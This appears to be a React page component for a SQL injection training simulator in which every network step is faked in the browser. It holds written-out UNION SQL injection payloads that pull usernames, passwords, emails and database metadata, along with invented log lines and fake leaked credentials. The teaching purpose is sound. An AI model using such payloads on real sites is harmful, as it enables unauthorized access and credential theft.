import React, { useState, useEffect, useRef } from 'react';
import { Link } from 'react-router-dom';
import { ArrowLeft, Globe, Terminal, Play, RotateCcw, ShieldAlert, Server, Wifi, Cpu, CheckCircle2, XCircle, Code, Database } from 'lucide-react';
import { saveTestLog } from '../utils/logger';

export default function RemoteUnionAttack() {
  const [targetUrl, setTargetUrl] = useState('daily-news.com/article?id=5');
  const [payload, setPayload] = useState("' UNION SELECT 1,username,password,4 FROM users --");
  const [simulating, setSimulating] = useState(false);
  const [currentStep, setCurrentStep] = useState(0);
  const [consoleLogs, setConsoleLogs] = useState([]);
  const [simResult, setSimResult] = useState(null); // 'success' | 'failed' | null
  const [exposedData, setExposedData] = useState([]);
  const logsEndRef = useRef(null);

  const presets = [
    { name: "Daily News Portal", url: "daily-news.com/article?id=5", payload: "' UNION SELECT 1,username,password,4 FROM users --", desc: "Union injection targeting credentials" },
    { name: "Library Reviews Node", url: "reviews-books.org/view?item=2", payload: "' UNION SELECT 1,name,email,role FROM accounts --", desc: "Union query to leak customer accounts" },
    { name: "Product Inventory API", url: "corp-inventory.net/parts?id=99", payload: "' UNION SELECT null,db_version(),user(),null --", desc: "Union select querying DBMS metadata" }
  ];

  const handlePresetSelect = (preset) => {
    if (simulating) return;
    setTargetUrl(preset.url);
    setPayload(preset.payload);
    setSimResult(null);
    setExposedData([]);
    setCurrentStep(0);
    setConsoleLogs([]);
  };

  useEffect(() => {
    if (consoleLogs.length === 0) return;
    if (logsEndRef.current) {
      logsEndRef.current.scrollIntoView({ behavior: 'smooth' });
    }
  }, [consoleLogs]);

  const addLog = (text, type = 'info', delay = 0) => {
    return new Promise((resolve) => {
      setTimeout(() => {
        setConsoleLogs((prev) => [...prev, { text, type, timestamp: new Date().toLocaleTimeString() }]);
        resolve();
      }, delay);
    });
  };

  const handleSimulate = async () => {
    if (simulating) return;
    if (!targetUrl) {
      alert("Please enter a target URL!");
      return;
    }
    if (!payload) {
      alert("Please enter a SQL injection payload!");
      return;
    }

    setSimulating(true);
    setSimResult(null);
    setExposedData([]);
    setCurrentStep(1);
    setConsoleLogs([]);

    // Step 1: DNS
    await addLog(`[SYSTEM] Starting remote UNION attack scan against: ${targetUrl}`, 'system', 0);
    await addLog(`[DNS] Resolving hostname "${targetUrl.split('/')[0]}"...`, 'info', 500);
    const hostIp = `192.0.2.${Math.floor(Math.random() * 254) + 1}`;
    await addLog(`[DNS] Resolved hostname to server IP: ${hostIp}`, 'success', 600);
    
    // Step 2: TCP Handshake
    setCurrentStep(2);
    await addLog(`[CONNECT] Establishing SSL socket connection on ${hostIp}:443...`, 'info', 600);
    await addLog(`[CONNECT] SSL Handshake Successful. TLSv1.3 tunnel configured.`, 'success', 400);

    // Step 3: Probe Parameters
    setCurrentStep(3);
    const queryString = targetUrl.includes('?') ? targetUrl.split('?')[1] : 'id=1';
    const param = queryString.split('=')[0];
    await addLog(`[PROBE] Scanning URL parameters. Active parameter identified: "${param}"`, 'info', 700);
    await addLog(`[PROBE] Testing parameter type... Inferred type: INTEGER. Formulating injection array...`, 'info', 400);

    // Step 4: Inject Payload
    setCurrentStep(4);
    await addLog(`[PAYLOAD] Assembling SQL UNION query structure...`, 'info', 500);
    const fullInjectedUrl = `${targetUrl.split('?')[0]}?${param}=${encodeURIComponent(payload)}`;
    await addLog(`[HTTP] Dispatched GET request: GET https://${fullInjectedUrl} HTTP/1.1`, 'warning', 600);

    // Step 5: Verify Response
    setCurrentStep(5);
    await addLog(`[HTTP] Processing HTTP response stream from remote socket...`, 'info', 600);

    const isSuccess = payload.toLowerCase().includes("'") && 
                      payload.toLowerCase().includes("union") && 
                      payload.toLowerCase().includes("select");

    if (isSuccess) {
      await addLog(`[HTTP] Status 200 OK returned in 340ms.`, 'success', 700);
      await addLog(`[RESPONSE] Response content body matched structure: User-Table catalog inject detected.`, 'warning', 400);
      await addLog(`[ANALYSIS] Successfully parsed secondary table result columns! Dumping output buffer.`, 'success', 500);
      setSimResult('success');
      saveTestLog('UNION Attack', payload, 'EXPLOITED', `SELECT id, name, description FROM products WHERE id = '${payload}'`);

      if (payload.toLowerCase().includes("accounts")) {
        setExposedData([
          { c1: "1", c2: "Administrator", c3: "superadmin@reviews-books.org", c4: "Owner / Root" },
          { c1: "2", c2: "Alice Jenkins", c3: "alice@jenkins.net", c4: "Premium Customer" },
          { c1: "3", c2: "Bob Miller", c3: "bob.miller@corp.net", c4: "Developer Account" },
          { c1: "4", c2: "Guest Account", c3: "guest@reviews-books.org", c4: "Limited Guest" }
        ]);
      } else if (payload.toLowerCase().includes("db_version") || payload.toLowerCase().includes("user()")) {
        setExposedData([
          { c1: "NULL", c2: "PostgreSQL 15.2, compiled by Visual C++", c3: "pg_superuser@localhost", c4: "NULL" }
        ]);
      } else {
        setExposedData([
          { c1: "1", c2: "admin", c3: "admin123 (EXPOSED)", c4: "4 (ADMIN_ROLE)" },
          { c1: "2", c2: "alice", c3: "alice456 (EXPOSED)", c4: "4 (USER_ROLE)" },
          { c1: "3", c2: "bob", c3: "bob789 (EXPOSED)", c4: "4 (USER_ROLE)" }
        ]);
      }
    } else {
      await addLog(`[HTTP] Status 500 Internal Server Error returned in 150ms.`, 'danger', 700);
      await addLog(`[RESPONSE] Database error code detected: "Query column mismatch error".`, 'warning', 500);
      await addLog(`[ANALYSIS] The injected SELECT statement must contain the exact same number of columns as the original query.`, 'info', 400);
      await addLog(`[RESULT] EXPLOIT FAILED. Database query crashed or returned error message.`, 'danger', 500);
      setSimResult('failed');
      saveTestLog('UNION Attack', payload, 'BLOCKED', `SELECT id, name, description FROM products WHERE id = '${payload}'`);
    }

    setSimulating(false);
  };

  const handleClear = () => {
    if (simulating) return;
    setTargetUrl('daily-news.com/article?id=5');
    setPayload("' UNION SELECT 1,username,password,4 FROM users --");
    setConsoleLogs([]);
    setExposedData([]);
    setSimResult(null);
    setCurrentStep(0);
  };

  return (
    <div className="space-y-8 select-none w-full">
      {/* Back Link */}
      <Link to="/attacks" className="inline-flex items-center gap-2 text-xs font-mono text-cyber-dim hover:text-cyber-blue transition-colors">
        <ArrowLeft className="w-3.5 h-3.5" />
        back to attacks dashboard
      </Link>

      {/* Header Info */}
      <div className="flex flex-col gap-2 border-b border-cyber-border/40 pb-6 w-full">
        <h1 className="text-3xl font-extrabold text-cyber-title tracking-wide uppercase">
          Remote UNION SQL <span className="text-cyber-blue">Injection Environment</span>
        </h1>
        <p className="text-cyber-text text-sm text-justify w-full leading-relaxed font-medium">
          Simulate SQL UNION injections against remote endpoints. Exploit endpoints by appending database queries to original SELECT queries to retrieve unauthorized rows from other database tables.
        </p>
      </div>

      {/* Target Settings Card */}
      <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 relative overflow-hidden space-y-5 shadow-lg w-full">
        <span className="absolute top-0 left-0 right-0 h-[2px] bg-cyber-blue" />
        <h3 className="font-sans font-bold text-base text-cyber-title tracking-widest uppercase flex items-center gap-2">
          <Server className="w-4 h-4 text-cyber-blue" />
          Target Settings
        </h3>

        <div className="space-y-4 font-mono text-xs">
          {/* Target URL */}
          <div className="space-y-1.5">
            <label className="block text-[11px] font-bold text-cyber-blue uppercase tracking-wider">
              Target Parameter URL
            </label>
            <div className="relative">
              <Globe className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-cyber-dim/60" />
              <input
                type="text"
                value={targetUrl}
                onChange={(e) => setTargetUrl(e.target.value)}
                disabled={simulating}
                placeholder="daily-news.com/article?id=5"
                className="w-full bg-cyber-input border border-cyber-border rounded-lg pl-10 pr-4 py-2.5 text-cyber-text placeholder-cyber-dim/40 focus:outline-none focus:border-cyber-blue focus:ring-1 focus:ring-cyber-blue/20 transition-all font-bold tracking-wide"
              />
            </div>
          </div>

          {/* SQL Payload */}
          <div className="space-y-1.5">
            <label className="block text-[11px] font-bold text-cyber-blue uppercase tracking-wider">
              UNION SQL Payload
            </label>
            <div className="relative">
              <Code className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-cyber-dim/60" />
              <input
                type="text"
                value={payload}
                onChange={(e) => setPayload(e.target.value)}
                disabled={simulating}
                placeholder="' UNION SELECT 1,username,password,4 FROM users --"
                className="w-full bg-cyber-input border border-cyber-border rounded-lg pl-10 pr-4 py-2.5 text-cyber-text placeholder-cyber-dim/40 focus:outline-none focus:border-cyber-blue focus:ring-1 focus:ring-cyber-blue/20 transition-all text-cyber-red font-bold font-mono tracking-wider"
              />
            </div>
          </div>
        </div>

        {/* Execute & Reset Controls */}
        <div className="flex gap-3 pt-2">
          <button
            onClick={handleSimulate}
            disabled={simulating}
            className={`flex-1 flex items-center justify-center gap-2 bg-cyber-blue hover:bg-cyber-blue-light text-white py-3 rounded-lg text-xs font-bold uppercase tracking-wider transition-all cursor-pointer shadow-[0_0_15px_var(--accent-glow)] ${
              simulating ? 'opacity-50 cursor-not-allowed' : ''
            }`}
          >
            <Play className={`w-3.5 h-3.5 ${simulating ? 'animate-spin' : ''}`} />
            {simulating ? "Scanning..." : "Execute UNION Attack"}
          </button>
          <button
            onClick={handleClear}
            disabled={simulating}
            className={`p-3 bg-transparent hover:bg-cyber-border/30 border border-cyber-border text-cyber-dim hover:text-cyber-text rounded-lg transition-all cursor-pointer ${
              simulating ? 'opacity-50 cursor-not-allowed' : ''
            }`}
            title="Reset Forms"
          >
            <RotateCcw className="w-4 h-4" />
          </button>
        </div>
      </div>

      {/* Quick Presets */}
      <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 relative overflow-hidden space-y-4 w-full">
        <h3 className="font-sans font-bold text-xs text-cyber-dim tracking-widest uppercase">
          Vulnerable UNION Presets
        </h3>
        
        <div className="grid grid-cols-1 md:grid-cols-3 gap-4 font-mono">
          {presets.map((preset, idx) => (
            <button
              key={idx}
              onClick={() => handlePresetSelect(preset)}
              disabled={simulating}
              className="w-full text-left bg-cyber-black/40 hover:bg-cyber-blue/5 border border-cyber-border hover:border-cyber-blue/30 rounded-lg p-3.5 transition-all cursor-pointer group flex flex-col justify-between h-full"
            >
              <div className="w-full space-y-1.5">
                <div className="flex justify-between items-center gap-2">
                  <span className="text-xs font-bold text-cyber-title group-hover:text-cyber-blue transition-colors truncate">
                    {preset.name}
                  </span>
                  <span className="text-[8px] text-[#ffbd2e] border border-[#ffbd2e]/30 px-1.5 py-0.25 rounded bg-[#ffbd2e]/5 shrink-0 uppercase tracking-wider">
                    union_leak
                  </span>
                </div>
                <div className="text-[10px] text-cyber-dim font-bold truncate">
                  URL: {preset.url}
                </div>
              </div>
              <div className="text-[10px] text-cyber-blue-light mt-3 font-mono w-full border-t border-cyber-border/30 pt-2 shrink-0">
                Payload: <code className="bg-cyber-input px-1 py-0.5 rounded text-cyber-red break-all">{preset.payload}</code>
              </div>
            </button>
          ))}
        </div>
      </div>

      {/* Exploit Status & Console Monitor at Bottom */}
      <div className="w-full space-y-6 pt-4 flex flex-col items-center">
        {/* Simulation Progress Timeline */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 font-mono text-xs space-y-4 shadow-lg w-full">
          <div className="flex items-center justify-between">
            <span className="text-[10px] font-bold text-cyber-blue tracking-wider uppercase flex items-center gap-1.5">
              <Cpu className="w-3.5 h-3.5 text-cyber-blue" />
              status
            </span>
            <span className="text-[10px] text-cyber-dim font-bold">
              {currentStep === 0 ? "STANDBY" : `STAGE ${currentStep} / 5`}
            </span>
          </div>

          {/* Micro Progress Bar */}
          <div className="w-full bg-cyber-black h-1.5 rounded-full overflow-hidden border border-cyber-border">
            <div 
              className="bg-cyber-blue h-full transition-all duration-500 shadow-[0_0_8px_var(--accent-glow)]"
              style={{ width: `${(currentStep / 5) * 100}%` }}
            />
          </div>

          {/* Stages Icons Grid */}
          <div className="grid grid-cols-5 gap-2 text-center text-[9px] font-bold tracking-wider text-cyber-dim">
            <div className={currentStep >= 1 ? "text-cyber-blue" : ""}>1. DNS</div>
            <div className={currentStep >= 2 ? "text-cyber-blue" : ""}>2. TCP</div>
            <div className={currentStep >= 3 ? "text-cyber-blue" : ""}>3. PROBING</div>
            <div className={currentStep >= 4 ? "text-cyber-blue" : ""}>4. DISPATCH</div>
            <div className={currentStep >= 5 ? "text-cyber-blue" : ""}>5. VERIFY</div>
          </div>
        </div>

        {/* Console Monitor Panel */}
        <div className="bg-cyber-pre border border-cyber-border rounded-xl w-full flex flex-col overflow-hidden min-h-[350px] shadow-2xl relative">
          {/* Header bar */}
          <div className="bg-cyber-card border-b border-cyber-border/70 px-4 py-3 flex items-center justify-between shrink-0">
            <div className="flex items-center gap-2">
              <div className="w-2.5 h-2.5 rounded-full bg-cyber-red" />
              <div className="w-2.5 h-2.5 rounded-full bg-[#ffbd2e]" />
              <div className="w-2.5 h-2.5 rounded-full bg-cyber-green" />
              <span className="text-[10px] font-mono font-bold text-cyber-dim tracking-wider ml-2 uppercase flex items-center gap-1.5">
                <Terminal className="w-3.5 h-3.5" />
                terminal://{targetUrl.split('/')[0]}
              </span>
            </div>
            <div className="flex items-center gap-1 text-[9px] font-mono text-cyber-dim">
              <Wifi className="w-3 h-3 text-cyber-green animate-pulse" />
              ONLINE
            </div>
          </div>

          {/* Terminal Body */}
          <div className="flex-1 p-4 overflow-y-auto font-mono text-[11px] leading-relaxed space-y-2 max-h-[320px] custom-scrollbar">
            {consoleLogs.length === 0 ? (
              <div className="text-cyber-dim/40 h-full flex flex-col items-center justify-center text-center p-8 select-none">
                <Terminal className="w-10 h-10 mb-2 opacity-20" />
                <span>Interactive UNION Environment Idle.</span>
                <span className="text-[10px] block mt-1">Provide target configurations or click a Vulnerable Preset to automatically fill parameters and execute.</span>
              </div>
            ) : (
              consoleLogs.map((log, index) => {
                let colorClass = "text-cyber-text";
                if (log.type === 'system') colorClass = "text-cyber-blue font-bold";
                if (log.type === 'success') colorClass = "text-cyber-green font-bold";
                if (log.type === 'warning') colorClass = "text-[#ffbd2e] font-bold";
                if (log.type === 'danger') colorClass = "text-[#ff3a3a] font-bold";
                
                return (
                  <div key={index} className={`flex items-start gap-2 ${colorClass}`}>
                    <span className="text-cyber-dim/50 shrink-0 font-normal">[{log.timestamp}]</span>
                    <span className="whitespace-pre-wrap select-text">{log.text}</span>
                  </div>
                );
              })
            )}
            <div ref={logsEndRef} />
          </div>

          {/* Exposed Data Grid */}
          {simResult === 'success' && exposedData.length > 0 && (
            <div className="border-t border-cyber-border/70 p-4 bg-cyber-card/95 backdrop-blur-sm shrink-0 animate-fade-in space-y-3 max-h-[220px] overflow-y-auto">
              <div className="flex items-center justify-between">
                <span className="text-[10px] font-mono font-bold text-cyber-green uppercase tracking-wider flex items-center gap-1.5">
                  <Database className="w-3.5 h-3.5 text-cyber-green animate-pulse" />
                  Exposed Table Output Buffer (UNION Dump)
                </span>
                <span className="text-[9px] text-[#ff3a3a] border border-[#ff3a3a]/40 bg-[#ff3a3a]/10 px-2 py-0.5 rounded font-bold uppercase tracking-wider">
                  CREDENTIALS LEAKED
                </span>
              </div>

              <div className="overflow-x-auto">
                <table className="w-full border-collapse text-left text-[10px] font-mono">
                  <thead>
                    <tr className="border-b border-cyber-border text-cyber-dim">
                      <th className="pb-1 font-bold pl-2">Col 1</th>
                      <th className="pb-1 font-bold">Col 2 (Username/Val)</th>
                      <th className="pb-1 font-bold">Col 3 (Password/Email)</th>
                      <th className="pb-1 font-bold pr-2">Col 4 (Role/Host)</th>
                    </tr>
                  </thead>
                  <tbody>
                    {exposedData.map((row, idx) => (
                      <tr key={idx} className="border-b border-cyber-border/20 hover:bg-cyber-blue/[0.04] transition-colors text-cyber-text">
                        <td className="py-1.5 pl-2">{row.c1}</td>
                        <td className="py-1.5 text-cyber-title font-semibold select-all">{row.c2}</td>
                        <td className="py-1.5 text-cyber-blue-light select-all">{row.c3}</td>
                        <td className="py-1.5 text-cyber-green">{row.c4}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          )}
        </div>
      </div>

      {/* Educational Caution Alert */}
      <div className="bg-cyber-blue/5 border border-cyber-blue/30 rounded-xl p-4 text-xs font-mono leading-relaxed text-cyber-blue-light flex gap-3 items-start w-full">
        <ShieldAlert className="w-5 h-5 shrink-0 text-cyber-blue animate-pulse" />
        <div>
          <span className="font-bold text-cyber-title uppercase block mb-1">🛡 EDUCATIONAL SIMULATOR MODE</span>
          To comply with cyber safety frameworks and protect real-world systems, this module operates in a simulated laboratory. ⚙️
          No actual network requests are dispatched to remote servers; instead, the connection pipe, DNS lookups, TCP handshakes, 
          and exploit sequences are simulated in real-time in client memory for training purposes.
        </div>
      </div>
    </div>
  );
}
